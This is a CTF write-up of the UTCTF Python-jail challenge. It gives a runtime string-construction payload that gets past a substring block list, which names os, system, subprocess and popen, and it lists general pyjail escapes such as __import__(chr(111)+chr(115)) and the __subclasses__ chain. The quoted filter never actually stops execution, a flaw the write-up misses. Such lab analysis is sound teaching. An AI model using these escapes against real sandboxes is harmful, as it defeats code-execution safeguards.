---
title: "[UTCTF] Jail Break Write-up"
published: 2026-03-15
description: An analysis of the UTCTF Python sandbox and filter bypass.
category: CTF
tags: [CTF, writeup, pyjail, utctf]
draft: false
---
# UTCTF: Jail Break

## Problem Overview

- **Category**: Misc (Python Jail)
- **Topic**: Python sandbox escape and keyword filtering

### Challenge Source (`jail.py`)

The following excerpt shows the main components of the sandbox:

```python
_ENC = [0x37, 0x36, 0x24,...]
_KEY = 0x42

def _secret():
    return ''.join(chr(b ^ _KEY) for b in _ENC)

BANNED = [
    "import", "os", "sys", "system", "eval",
    "open", "read", "write", "subprocess", "pty",
    "popen", "secret", "_enc", "_key"
]

SAFE_BUILTINS = {
    "print": print, "vars": vars, "getattr": getattr,
    "chr": chr, "dir": dir,...  # globals/exec/eval etc. Hazard function removal
}

GLOBALS = {"__builtins__": SAFE_BUILTINS, "_secret": _secret}

while True:
    code = input(">>> ")
    for word in BANNED:
        if word.lower() in code.lower():   # Check input string
            print("[BLOCKED]")
    exec(compile(code, "<jail>", "exec"), GLOBALS)
```
---

## Analysis

### Step 1: Locating the Flag

The `_secret()` function applies XOR to each byte of `_ENC` using `_KEY` (`0x42`). The entry `"_secret": _secret` in `GLOBALS` makes this function available inside the sandbox. Calling it returns the flag.

### Step 2: Why Direct Calls Are Blocked

The `BANNED` list includes `"secret"`. The filter checks **the entire input string** using `word in code.lower()`, so it blocks any input containing the substring `secret`, regardless of case.

```
>>> _secret()          # BLOCKED - 'secret' include
>>> _secret            # BLOCKED - 'secret' include
>>> vars()['_secret']  # BLOCKED - 'secret' include
>>> '_' + 'secret'     # BLOCKED - 'secret' include
```

### Step 3: Runtime String Construction

The filter examines **source text**, not **strings created at runtime**.

The following expression illustrates how `chr()` and string concatenation can construct `_secret` **at runtime**.

```
'_secret' = chr(95) + 'se' + 'cret'
```

- `chr(95)` produces `_` (an underscore).
- `'se'` contains `s` and `e`, neither of which appears individually in `BANNED`.
- `'cret'` contains `c`, `r`, `e`, and `t`, none of which appears individually in `BANNED`.

The source passes the check because it does not contain the contiguous substring `secret`. At runtime, `chr(95)+'se'+'cret'` evaluates to `_secret`.

### Step 4: Accessing `GLOBALS` with `vars()`

`SAFE_BUILTINS` includes `vars`. With no arguments, `vars()` returns the current namespace as a dictionary. Because the sandbox executes the code with `exec(code, GLOBALS)`, that dictionary is `GLOBALS`.

```python
vars()['_secret']   # == GLOBALS['_secret'] == _secret function
vars()['_secret']() # == _secret() call
```

---

## Final Payload

```python
print(vars()[chr(95)+'se'+'cret']())
```

The expression evaluates as follows:
1. `chr(95)` returns `'_'`.
2. `chr(95)+'se'+'cret'` produces `'_secret'` at runtime.
3. `vars()['_secret']` retrieves the `_secret` function object.
4. `vars()['_secret']()` calls `_secret()` and returns the flag.
5. `print(...)` displays the result.

### Verifying the Filter Result

```python
BANNED = ['import','os','sys','system','eval','open','read',
          'write','subprocess','pty','popen','secret','_enc','_key']

payload = "print(vars()[chr(95)+'se'+'cret']())"
blocked = any(word in payload.lower() for word in BANNED)
# blocked = False  ← passing!
```

---

## Execution Result

```
==================================================
  Welcome to PyJail v1.0
  Escape to get the flag!
==================================================

>>> print(vars()[chr(95)+'se'+'cret']())
utflag{py_ja1l_3sc4p3_m4st3r}
```

---

## Flag

```
utflag{py_ja1l_3sc4p3_m4st3r}
```

---

## Alternative: Decoding the Flag from the Source

With direct access to `jail.py`, I could compute the flag locally from `_ENC` and `_KEY` without connecting to the server.

```python
_ENC = [0x37, 0x36, 0x24, 0x2e, 0x23, 0x25, 0x39, 0x32, 0x3b, 0x1d,
        0x28, 0x23, 0x73, 0x2e, 0x1d, 0x71, 0x31, 0x21, 0x76, 0x32,
        0x71, 0x1d, 0x2f, 0x76, 0x31, 0x36, 0x71, 0x30, 0x3f]
_KEY = 0x42
print(''.join(chr(b ^ _KEY) for b in _ENC))
# utflag{py_ja1l_3sc4p3_m4st3r}
```

---

## Summary

| Item | Finding |
|---|---|
| Flag location | Return value of `GLOBALS['_secret']()` |
| Filter | Checks the input for prohibited **substrings** |
| Filter bypass | Combines `chr()` with string fragments at runtime |
| Namespace access | `vars()` returns the `GLOBALS` dictionary, where `['_secret']` identifies the function |
| Key observation | **Runtime string generation** can bypass a filter that examines only source text |

---

## Common PyJail Filter Bypasses

### 1. Combining Characters with `chr()`

```python
# 'os' detour
__import__(chr(111)+chr(115))           # chr(111)='o', chr(115)='s'
```

### 2. Splitting Strings

```python
# 'system' detour
'sys'+'tem'
's'+'y'+'s'+'t'+'e'+'m'
```

### 3. Recovering Built-ins Through the `__class__.__mro__` Chain

```python
# object → Access risk classes with subclass navigation
().__class__.__mro__[-1].__subclasses__()
```

### 4. Using `getattr`

```python
# Construct the attribute name as a string to bypass the filter.
getattr(some_obj, 'dange'+'rous_method')()
```

### 5. Using an `f-string` or `format`

```python
# Runtime string generation
f"{'sec'+'ret'}"
```

---

## Related Topics

- **Python sandbox escapes**: The roles of `__builtins__`, `__class__`, and `__mro__` chains.
- **Server-side template injection (SSTI)**: A related form of runtime escape.
- **AST-based filtering**: Inspecting nodes after `ast.parse()` provides more control than checking strings alone.

`GPT` wrote this review.

I encountered the challenge while looking for cryptography problems. Of the two solutions, only the XOR approach occurred to me initially, and I used it to solve the challenge. While preparing this review, I identified the second approach and came to understand what I believe was the intended solution.
